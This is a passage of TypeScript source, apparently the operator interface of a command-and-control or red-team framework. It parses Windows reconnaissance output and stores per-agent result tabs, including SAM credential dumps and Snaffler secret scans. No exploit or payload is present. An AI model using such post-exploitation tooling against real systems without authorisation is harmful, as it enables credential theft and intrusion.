    } else if (tokens.length === 4) {
      // UDP line (no state): proto, localAddr, foreignAddr, pid
      entries.push({
        proto: tokens[0],
        localAddress: tokens[1],
        foreignAddress: tokens[2],
        state: "",
        pid: tokens[3],
      });
    }
  }
  return entries;
}

// Parse a single CSV line, handling quoted fields with escaped quotes ("")
export function parseCsvLine(line: string): string[] {
  const fields: string[] = [];
  let i = 0;
  while (i < line.length) {
    if (line[i] === '"') {
      i++; // skip opening quote
      let val = "";
      while (i < line.length) {
        if (line[i] === '"') {
          if (i + 1 < line.length && line[i + 1] === '"') {
            val += '"';
            i += 2;
          } else {
            i++; // skip closing quote
            break;
          }
        } else {
          val += line[i];
          i++;
        }
      }
      fields.push(val);
      if (i < line.length && line[i] === ',') i++;
    } else {
      const start = i;
      while (i < line.length && line[i] !== ',') i++;
      fields.push(line.substring(start, i));
      if (i < line.length) i++;
    }
  }
  return fields;
}

// Parse column-based output from: whoami /priv
// Uses === separator line to determine column positions (same as parseTasklist)
export function parseWhoamiPriv(raw: string): PrivilegeEntry[] {
  const lines = raw.split(/\r?\n/);
  const entries: PrivilegeEntry[] = [];

  const sepIdx = lines.findIndex((l) => l.trimEnd().startsWith("==="));
  if (sepIdx < 0) return entries;

  const cols = parseColumns(lines[sepIdx]);
  // Need at least: Privilege Name, Description, State
  if (cols.length < 3) return entries;

  for (let i = sepIdx + 1; i < lines.length; i++) {
    const line = lines[i];
    if (!line.trimEnd()) continue;

    const name = line.substring(cols[0], cols[1]).trim();
    const description = line.substring(cols[1], cols[2]).trim();
    const state = line.substring(cols[2]).trim();

    if (name) {
      entries.push({ name, description, state });
    }
  }
  return entries;
}

// Parse CSV output from: Get-CimInstance Win32_Service | Select Name,DisplayName,State,PathName,ProcessId | ConvertTo-Csv
// Header: "Name","DisplayName","State","PathName","ProcessId"
export function parseServicesCsv(raw: string): ServiceEntry[] {
  const lines = raw.split(/\r?\n/);
  const entries: ServiceEntry[] = [];

  // Find header line
  const headerIdx = lines.findIndex((l) => l.trim().startsWith('"Name"'));
  if (headerIdx < 0) return entries;

  const headers = parseCsvLine(lines[headerIdx].trim());
  const nameIdx = headers.indexOf("Name");
  const displayIdx = headers.indexOf("DisplayName");
  const stateIdx = headers.indexOf("State");
  const pathIdx = headers.indexOf("PathName");
  const pidIdx = headers.indexOf("ProcessId");

  for (let i = headerIdx + 1; i < lines.length; i++) {
    const line = lines[i].trim();
    if (!line) continue;
    const fields = parseCsvLine(line);
    const name = nameIdx >= 0 ? fields[nameIdx] ?? "" : "";
    if (!name) continue;
    entries.push({
      name,
      displayName: displayIdx >= 0 ? fields[displayIdx] ?? "" : "",
      state: stateIdx >= 0 ? fields[stateIdx] ?? "" : "",
      pathName: pathIdx >= 0 ? fields[pathIdx] ?? "" : "",
      pid: pidIdx >= 0 ? fields[pidIdx] ?? "" : "",
    });
  }
  return entries;
}

// Backward compat: also parse sc.exe query output
export function parseScQuery(raw: string): ServiceEntry[] {
  const entries: ServiceEntry[] = [];
  const lines = raw.split(/\r?\n/);

  let name = "";
  let displayName = "";
  let state = "";
  let pid = "";

  for (const line of lines) {
    const trimmed = line.trim();

    if (trimmed.startsWith("SERVICE_NAME:")) {
      if (name) {
        entries.push({ name, displayName, state, pid, pathName: "" });
      }
      name = trimmed.substring(13).trim();
      displayName = "";
      state = "";
      pid = "";
    } else if (trimmed.startsWith("DISPLAY_NAME:")) {
      displayName = trimmed.substring(13).trim();
    } else if (trimmed.startsWith("STATE")) {
      const colonIdx = trimmed.indexOf(":");
      if (colonIdx >= 0) {
        const val = trimmed.substring(colonIdx + 1).trim();
        const parts = val.split(/\s+/);
        state = parts.length >= 2 ? parts[1] : val;
      }
    } else if (trimmed.startsWith("PID")) {
      const colonIdx = trimmed.indexOf(":");
      if (colonIdx >= 0) {
        pid = trimmed.substring(colonIdx + 1).trim();
      }
    }
  }

  if (name) {
    entries.push({ name, displayName, state, pid, pathName: "" });
  }

  return entries;
}

// Parse CSV output from: schtasks /query /fo CSV /v
// Key headers: "TaskName","Status","Next Run Time","Task To Run","Run As User"
export function parseSchtasks(raw: string): ScheduledTaskEntry[] {
  const lines = raw.split(/\r?\n/);
  const entries: ScheduledTaskEntry[] = [];
  const seen = new Set<string>();

  // Find header line (starts with "HostName" or "TaskName" quoted)
  const headerIdx = lines.findIndex((l) => {
    const t = l.trim();
    return t.startsWith('"HostName"') || t.startsWith('"TaskName"');
  });
  if (headerIdx < 0) return entries;

  const headers = parseCsvLine(lines[headerIdx].trim());
  const taskNameIdx = headers.indexOf("TaskName");
  const statusIdx = headers.indexOf("Status");
  const nextRunIdx = headers.indexOf("Next Run Time");
  const commandIdx = headers.indexOf("Task To Run");
  const runAsIdx = headers.indexOf("Run As User");

  if (taskNameIdx < 0) return entries;

  for (let i = headerIdx + 1; i < lines.length; i++) {
    const line = lines[i].trim();
    if (!line) continue;
    // schtasks repeats the header row for each folder — skip them
    if (line.startsWith('"HostName"') || line.startsWith('"TaskName"')) continue;
    const fields = parseCsvLine(line);
    const taskName = fields[taskNameIdx] ?? "";
    if (!taskName) continue;
    // schtasks emits one row per trigger — deduplicate by task name
    if (seen.has(taskName)) continue;
    seen.add(taskName);
    entries.push({
      taskName,
      status: statusIdx >= 0 ? fields[statusIdx] ?? "" : "",
      nextRun: nextRunIdx >= 0 ? fields[nextRunIdx] ?? "" : "",
      command: commandIdx >= 0 ? fields[commandIdx] ?? "" : "",
      runAsUser: runAsIdx >= 0 ? fields[runAsIdx] ?? "" : "",
    });
  }
  return entries;
}

export const useActionTabStore = create<ActionTabState>()(
  persist(
    (set) => ({
  activeTab: "log",
  setActiveTab: (tab) => set({ activeTab: tab }),
  processTabs: {},
  addProcessResult: (result) =>
    set((state) => ({
      processTabs: { ...state.processTabs, [result.agentId]: result },
      activeTab: processTabId(result.agentId),
    })),
  removeProcessTab: (agentId) =>
    set((state) => {
      const { [agentId]: _, ...rest } = state.processTabs;
      return {
        processTabs: rest,
        // If we're closing the active tab, switch back to log
        activeTab: state.activeTab === processTabId(agentId) ? "log" : state.activeTab,
      };
    }),
  clearProcessTabs: () => set({ processTabs: {}, activeTab: "log" }),
  netstatTabs: {},
  addNetstatResult: (result) =>
    set((state) => ({
      netstatTabs: { ...state.netstatTabs, [result.agentId]: result },
      activeTab: netstatTabId(result.agentId),
    })),
  removeNetstatTab: (agentId) =>
    set((state) => {
      const { [agentId]: _, ...rest } = state.netstatTabs;
      return {
        netstatTabs: rest,
        activeTab: state.activeTab === netstatTabId(agentId) ? "log" : state.activeTab,
      };
    }),
  serviceTabs: {},
  addServiceResult: (result) =>
    set((state) => ({
      serviceTabs: { ...state.serviceTabs, [result.agentId]: result },
      activeTab: serviceTabId(result.agentId),
    })),
  removeServiceTab: (agentId) =>
    set((state) => {
      const { [agentId]: _, ...rest } = state.serviceTabs;
      return {
        serviceTabs: rest,
        activeTab: state.activeTab === serviceTabId(agentId) ? "log" : state.activeTab,
      };
    }),
  scheduledTaskTabs: {},
  addScheduledTaskResult: (result) =>
    set((state) => ({
      scheduledTaskTabs: { ...state.scheduledTaskTabs, [result.agentId]: result },
      activeTab: scheduledTaskTabId(result.agentId),
    })),
  removeScheduledTaskTab: (agentId) =>
    set((state) => {
      const { [agentId]: _, ...rest } = state.scheduledTaskTabs;
      return {
        scheduledTaskTabs: rest,
        activeTab: state.activeTab === scheduledTaskTabId(agentId) ? "log" : state.activeTab,
      };
    }),
  privilegeTabs: {},
  addPrivilegeResult: (result) =>
    set((state) => ({
      privilegeTabs: { ...state.privilegeTabs, [result.agentId]: result },
      activeTab: privilegeTabId(result.agentId),
    })),
  removePrivilegeTab: (agentId) =>
    set((state) => {
      const { [agentId]: _, ...rest } = state.privilegeTabs;
      return {
        privilegeTabs: rest,
        activeTab: state.activeTab === privilegeTabId(agentId) ? "log" : state.activeTab,
      };
    }),
  samDumpTabs: {},
  addSamDumpResult: (result) =>
    set((state) => ({
      samDumpTabs: { ...state.samDumpTabs, [result.agentId]: result },
      activeTab: samDumpTabId(result.agentId),
    })),
  removeSamDumpTab: (agentId) =>
    set((state) => {
      const { [agentId]: _, ...rest } = state.samDumpTabs;
      return {
        samDumpTabs: rest,
        activeTab: state.activeTab === samDumpTabId(agentId) ? "log" : state.activeTab,
      };
    }),
  snafflerTabs: {},
  addSnafflerResult: (result) =>
    set((state) => ({
      snafflerTabs: { ...state.snafflerTabs, [result.scanId]: result },
      // Only switch tab on first result (tab creation), not on updates
      activeTab: state.snafflerTabs[result.scanId] ? state.activeTab : snafflerTabId(result.scanId),
    })),
  removeSnafflerTab: (scanId) =>
    set((state) => {
      const { [scanId]: _, ...rest } = state.snafflerTabs;
      return {
        snafflerTabs: rest,
        activeTab: state.activeTab === snafflerTabId(scanId) ? "log" : state.activeTab,
      };
    }),
  fileBrowserTabs: {},
  initFileBrowser: (agentId, startPath) =>
    set((state) => ({
      fileBrowserTabs: {
        ...state.fileBrowserTabs,
        [agentId]: {
          currentPath: startPath,
          cache: {},
          drives: null,
          pendingPath: startPath,
          error: null,
        },
      },
      activeTab: fileBrowserTabId(agentId),
    })),
  updateFileBrowserListing: (agentId, path, entries) =>
    set((state) => {
      const browser = state.fileBrowserTabs[agentId];
      if (!browser) return state;
      const newCache: Record<string, DirListing> = {
        ...browser.cache,
        [path]: { entries, timestamp: new Date().toISOString() },
      };
      // Evict oldest entries if cache exceeds 200
      const keys = Object.keys(newCache);
      if (keys.length > 200) {
        const sorted = keys.sort((a, b) => (newCache[a].timestamp > newCache[b].timestamp ? 1 : -1));
        for (const k of sorted.slice(0, keys.length - 200)) {
          delete newCache[k];
        }
      }
      return {
        fileBrowserTabs: {
          ...state.fileBrowserTabs,
          [agentId]: {
            ...browser,
            cache: newCache,
            pendingPath: browser.pendingPath === path ? null : browser.pendingPath,
            error: null,
          },
        },
      };
    }),
  updateFileBrowserDrives: (agentId, drives) =>
    set((state) => {
      const browser = state.fileBrowserTabs[agentId];
      if (!browser) return state;
      return {
        fileBrowserTabs: {
          ...state.fileBrowserTabs,
          [agentId]: { ...browser, drives, pendingPath: null, error: null },
        },
      };
    }),
  setFileBrowserPath: (agentId, path) =>
    set((state) => {
      const browser = state.fileBrowserTabs[agentId];
      if (!browser) return state;
      return {
        fileBrowserTabs: {
          ...state.fileBrowserTabs,
          [agentId]: { ...browser, currentPath: path, error: null },
        },
      };
    }),
  setFileBrowserPending: (agentId, path) =>
    set((state) => {
      const browser = state.fileBrowserTabs[agentId];
      if (!browser) return state;
      return {
        fileBrowserTabs: {
          ...state.fileBrowserTabs,
          [agentId]: { ...browser, pendingPath: path },
        },
      };
    }),
  setFileBrowserError: (agentId, error) =>
    set((state) => {
      const browser = state.fileBrowserTabs[agentId];
      if (!browser) return state;
      return {
        fileBrowserTabs: {
          ...state.fileBrowserTabs,
          [agentId]: { ...browser, error, pendingPath: null },
        },
      };
    }),
  removeFileBrowserTab: (agentId) =>
    set((state) => {
      const { [agentId]: _, ...rest } = state.fileBrowserTabs;
      return {
        fileBrowserTabs: rest,
        activeTab: state.activeTab === fileBrowserTabId(agentId) ? "log" : state.activeTab,
      };
    }),
}),
    {
      name: "paradigm-action-tabs",
      storage: createJSONStorage(() => idbStorage),
      onRehydrateStorage: () => (state) => {
        if (!state) return;
        const updates: Record<string, SnafflerResult> = {};
        let needsUpdate = false;
        for (const key in state.snafflerTabs) {
          if (state.snafflerTabs[key]?.scanning) {
            updates[key] = { ...state.snafflerTabs[key], scanning: false };
            needsUpdate = true;
          }
        }
        if (needsUpdate) {
          useActionTabStore.setState((s) => ({
            snafflerTabs: { ...s.snafflerTabs, ...updates },
          }));
        }
      },
      partialize: (state) => ({
        activeTab: state.activeTab,
        processTabs: state.processTabs,
        netstatTabs: state.netstatTabs,
        serviceTabs: state.serviceTabs,
        scheduledTaskTabs: state.scheduledTaskTabs,
        privilegeTabs: state.privilegeTabs,
        samDumpTabs: state.samDumpTabs,
        snafflerTabs: state.snafflerTabs,
        fileBrowserTabs: state.fileBrowserTabs,
      }),
    },
  ),
);
